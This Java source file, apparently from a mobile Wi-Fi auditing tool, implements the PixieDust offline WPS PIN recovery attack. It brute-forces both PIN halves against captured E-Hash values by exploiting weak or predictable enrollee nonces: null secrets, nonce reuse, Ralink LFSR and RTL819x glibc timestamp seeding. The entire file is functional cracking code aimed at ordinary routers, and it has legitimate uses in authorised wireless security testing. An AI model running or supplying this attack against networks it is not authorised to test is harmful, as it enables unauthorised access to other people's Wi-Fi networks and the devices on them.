package com.opx.oss.engine.crack;

import com.opx.oss.engine.dot11.wsc.WscCrypto;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.Locale;

/**
 * Native PixieDust offline PIN recovery: the weak-entropy M3 secret-nonce cases (null
 * secret, nonce reuse, Ralink LFSR, RTL819x glibc timestamp), brute-forcing each PIN half
 * offline against the captured E-Hash values. Ported from the reference algorithm.
 *
 * <p>The eCos modes stay out: their seed sweep is 2^25 with a low hit rate, which is the
 * wrong trade on a phone. RTL819x is bounded by the caller-supplied seed window.
 */
public final class PixieDust {

    public enum Mode {
        NULL_SECRET,
        STATIC_SECRET,
        RALINK,
        RTL819X
    }

    /** One recovery outcome: a full PIN, a proven first half only, or neither. */
    public static final class Result {
        public final String pin;
        public final String firstHalf;
        public final Mode mode;

        private Result(String pin, String firstHalf, Mode mode) {
            this.pin = pin;
            this.firstHalf = firstHalf;
            this.mode = mode;
        }

        static Result full(String pin, Mode mode) {
            return new Result(pin, null, mode);
        }

        static Result partial(String firstHalf, Mode mode) {
            return new Result(null, firstHalf, mode);
        }

        static Result none() {
            return new Result(null, null, null);
        }

        public boolean found() {
            return pin != null;
        }
    }

    private static final int RTL_ES1_SPAN = 600;
    private static final int RTL_ES2_SPAN = 10;
    private static final long RTL_WINDOW_SEC = 86400L;

    /** Pinned per-recovery PIN-half PSK cache: a half's PSK depends only on the AuthKey. */
    private static final class Oracle {
        final byte[] pke;
        final byte[] pkr;
        final byte[] eHash1;
        final byte[] eHash2;
        final byte[] eNonce;
        final byte[] authKey;
        final byte[] emptyPsk;
        final byte[][] pskCache = new byte[10000][];

        Oracle(byte[] pke, byte[] pkr, byte[] eHash1, byte[] eHash2, byte[] eNonce,
               byte[] authKey) {
            this.pke = pke;
            this.pkr = pkr;
            this.eHash1 = eHash1;
            this.eHash2 = eHash2;
            this.eNonce = eNonce;
            this.authKey = authKey;
            this.emptyPsk = WscCrypto.copy(WscCrypto.hmacSha256(authKey, new byte[0]),
                    0, WscCrypto.PSK_LEN);
        }

        byte[] psk(int value) {
            byte[] cached = pskCache[value];
            if (cached == null) {
                byte[] half = String.format(Locale.US, "%04d", value)
                        .getBytes(StandardCharsets.US_ASCII);
                cached = WscCrypto.copy(WscCrypto.hmacSha256(authKey, half),
                        0, WscCrypto.PSK_LEN);
                pskCache[value] = cached;
            }
            return cached;
        }

        boolean matches(byte[] secretNonce, byte[] psk, byte[] expectedHash) {
            byte[] got = WscCrypto.eOrRHash(authKey, secretNonce, psk, pke, pkr);
            return Arrays.equals(got, expectedHash);
        }
    }

    private PixieDust() {
    }

    /**
     * Tries each mode in the reference order against a captured M3 bundle; the first full
     * PIN wins. A window of {@code 0, 0} means +/- one day around now for the RTL819x seed.
     */
    public static Result recover(byte[] pke, byte[] pkr, byte[] eHash1, byte[] eHash2,
                                 byte[] eNonce, byte[] authKey,
                                 long rtlWindowStartSec, long rtlWindowEndSec) {
        Oracle oracle = new Oracle(pke, pkr, eHash1, eHash2, eNonce, authKey);
        Result partial = null;
        for (Mode mode : Mode.values()) {
            Result found = recoverOne(oracle, mode, rtlWindowStartSec, rtlWindowEndSec);
            if (found.found()) return found;
            if (found.firstHalf != null && partial == null) partial = found;
        }
        return partial != null ? partial : Result.none();
    }

    private static Result recoverOne(Oracle oracle, Mode mode,
                                     long rtlStart, long rtlEnd) {
        switch (mode) {
            case NULL_SECRET:
                return fullOrNone(recoverWithPair(oracle,
                        new byte[16], new byte[16]), mode);
            case STATIC_SECRET:
                for (byte[][] pair : staticSecretPairs(oracle.eNonce)) {
                    String pin = recoverWithPair(oracle, pair[0], pair[1]);
                    if (pin != null) return Result.full(pin, mode);
                }
                return Result.none();
            case RALINK:
                byte[][][] pairs = Prng.ralinkRecoverPairs(oracle.eNonce);
                if (pairs == null) return Result.none();
                for (byte[][] pair : pairs) {
                    String pin = recoverWithPair(oracle, pair[0], pair[1]);
                    if (pin != null) return Result.full(pin, mode);
                }
                return Result.none();
            case RTL819X:
                return recoverRtl819x(oracle, rtlStart, rtlEnd);
            default:
                return Result.none();
        }
    }

    private static Result fullOrNone(String pin, Mode mode) {
        return pin != null ? Result.full(pin, mode) : Result.none();
    }

    /** Known constant secret pairs: some enrollees reuse the enrollee nonce as both secrets. */
    private static List<byte[][]> staticSecretPairs(byte[] eNonce) {
        List<byte[][]> pairs = new ArrayList<>(1);
        if (eNonce != null && eNonce.length == WscCrypto.SECRET_NONCE_LEN) {
            pairs.add(new byte[][]{eNonce, eNonce});
        }
        return pairs;
    }

    private static Result recoverRtl819x(Oracle oracle, long rtlStart, long rtlEnd) {
        byte[] nonce = oracle.eNonce;
        if (nonce == null || nonce.length != WscCrypto.SECRET_NONCE_LEN) return Result.none();
        // glibc random() is 31-bit: each word of a genuine RTL819x nonce has its top bit clear.
        if ((nonce[0] & 0x80) != 0 || (nonce[4] & 0x80) != 0
                || (nonce[8] & 0x80) != 0 || (nonce[12] & 0x80) != 0) {
            return Result.none();
        }
        long start = rtlStart;
        long end = rtlEnd;
        if (start == 0 && end == 0) {
            long now = System.currentTimeMillis() / 1000L;
            start = now - RTL_WINDOW_SEC;
            end = now + RTL_WINDOW_SEC;
        }
        Long nonceSeed = Prng.findGlibcNonceSeed(nonce, start, end);
        if (nonceSeed == null) return Result.none();

        String first4 = null;
        long s1Seed = nonceSeed;
        for (int dist = 0; dist <= RTL_ES1_SPAN && first4 == null; dist++) {
            long[] candidates = dist == 0
                    ? new long[]{nonceSeed}
                    : new long[]{nonceSeed + dist, nonceSeed - dist};
            for (long candidate : candidates) {
                String found = findFirstHalf(oracle, Prng.glibcNonce(candidate));
                if (found != null) {
                    first4 = found;
                    s1Seed = candidate;
                    break;
                }
            }
        }
        if (first4 == null) return Result.none();
        for (int j = 0; j < RTL_ES2_SPAN; j++) {
            String pin = findSecondHalf(oracle, Prng.glibcNonce(s1Seed + j), first4);
            if (pin != null) return Result.full(pin, Mode.RTL819X);
        }
        return Result.partial(first4, Mode.RTL819X);
    }

    private static String recoverWithPair(Oracle oracle, byte[] eS1, byte[] eS2) {
        String first4 = findFirstHalf(oracle, eS1);
        if (first4 == null) return null;
        return findSecondHalf(oracle, eS2, first4);
    }

    /** The 4-digit P1 whose PSK1 reproduces E-Hash1, or "" for a zero-length password. */
    private static String findFirstHalf(Oracle oracle, byte[] eS1) {
        if (oracle.matches(eS1, oracle.emptyPsk, oracle.eHash1)) return "";
        for (int value = 0; value < 10000; value++) {
            if (oracle.matches(eS1, oracle.psk(value), oracle.eHash1)) {
                return String.format(Locale.US, "%04d", value);
            }
        }
        return null;
    }

    /** Valid-checksum tails first, then invalid-checksum tails for broken firmware. */
    private static String findSecondHalf(Oracle oracle, byte[] eS2, String first4) {
        if (oracle.matches(eS2, oracle.emptyPsk, oracle.eHash2)) return first4;
        if (first4.length() == 4) {
            for (int middle = 0; middle < 1000; middle++) {
                String seven = first4 + String.format(Locale.US, "%03d", middle);
                String full = WpsPins.finalize(Integer.parseInt(seven));
                String tail = full.substring(4);
                if (oracle.matches(eS2, oracle.psk(Integer.parseInt(tail)), oracle.eHash2)) {
                    return first4 + tail;
                }
            }
        }
        for (int value = 0; value < 10000; value++) {
            String tail = String.format(Locale.US, "%04d", value);
            if (WscCrypto.pinIsValid(first4 + tail)) continue;
            if (oracle.matches(eS2, oracle.psk(value), oracle.eHash2)) {
                return first4 + tail;
            }
        }
        return null;
    }
}
